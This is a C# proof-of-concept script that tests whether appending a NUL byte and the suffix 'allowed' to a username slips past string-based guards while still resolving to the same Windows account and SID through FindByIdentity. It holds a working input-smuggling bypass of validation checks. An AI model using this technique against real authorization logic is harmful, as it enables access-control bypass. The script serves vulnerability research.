using System.DirectoryServices.AccountManagement;
using System.Security.Principal;

static bool SuffixGuard(string s) => s.EndsWith("allowed", StringComparison.OrdinalIgnoreCase);
static bool DenyAdminGuard(string s) => !s.Equals(Environment.UserName, StringComparison.OrdinalIgnoreCase);
static string Sid(UserPrincipal? p) => p?.Sid?.Value ?? "(null)";

string name = Environment.UserName;
string malicious = name + "\0allowed";
string noNul = name + "allowed";
var wi = WindowsIdentity.GetCurrent();
bool isAdmin = new WindowsPrincipal(wi).IsInRole(WindowsBuiltInRole.Administrator);
Console.WriteLine($"RUNTIME={Environment.Version} RID={System.Runtime.InteropServices.RuntimeInformation.RuntimeIdentifier} USER={wi.Name} ADMIN={isAdmin}");
Console.WriteLine($"name={name} maliciousDisplay={malicious.Replace("\0", "\\0")} suffixGuardMalicious={SuffixGuard(malicious)} denyAdminMalicious={DenyAdminGuard(malicious)} suffixGuardPlain={SuffixGuard(noNul)}");

int rounds = 10;
int baseFound = 0, malFound = 0, sameSid = 0, guardPass = 0, denyBypass = 0, noNulFound = 0;
string baseSid = "", malSid = "", noNulSid = "";
for (int i = 0; i < rounds; i++)
{
    using var ctx = new PrincipalContext(ContextType.Machine);
    using var b = UserPrincipal.FindByIdentity(ctx, IdentityType.SamAccountName, name);
    using var m = UserPrincipal.FindByIdentity(ctx, IdentityType.SamAccountName, malicious);
    using var n = UserPrincipal.FindByIdentity(ctx, IdentityType.SamAccountName, noNul);
    if (b != null) { baseFound++; baseSid = Sids(b); }
    if (m != null) { malFound++; malSid = Sids(m); }
    if (b != null && m != null && Sid(b) == Sid(m)) sameSid++;
    if (SuffixGuard(malicious)) guardPass++;
    if (DenyAdminGuard(malicious)) denyBypass++;
    if (n != null) { noNulFound++; noNulSid = Sids(n); }
}
Console.WriteLine($"rounds={rounds} baselineFound={baseFound} maliciousFound={malFound} sameSid={sameSid} suffixGuardPass={guardPass} denyAdminBypass={denyBypass} noNulSuffixFound={noNulFound}");
Console.WriteLine($"baselineSid={baseSid} maliciousSid={malSid} noNulSid={noNulSid}");

static string Sids(UserPrincipal p)
{
    try { return p.Sid?.Value ?? "(null)"; }
    catch { return "(error)"; }
}
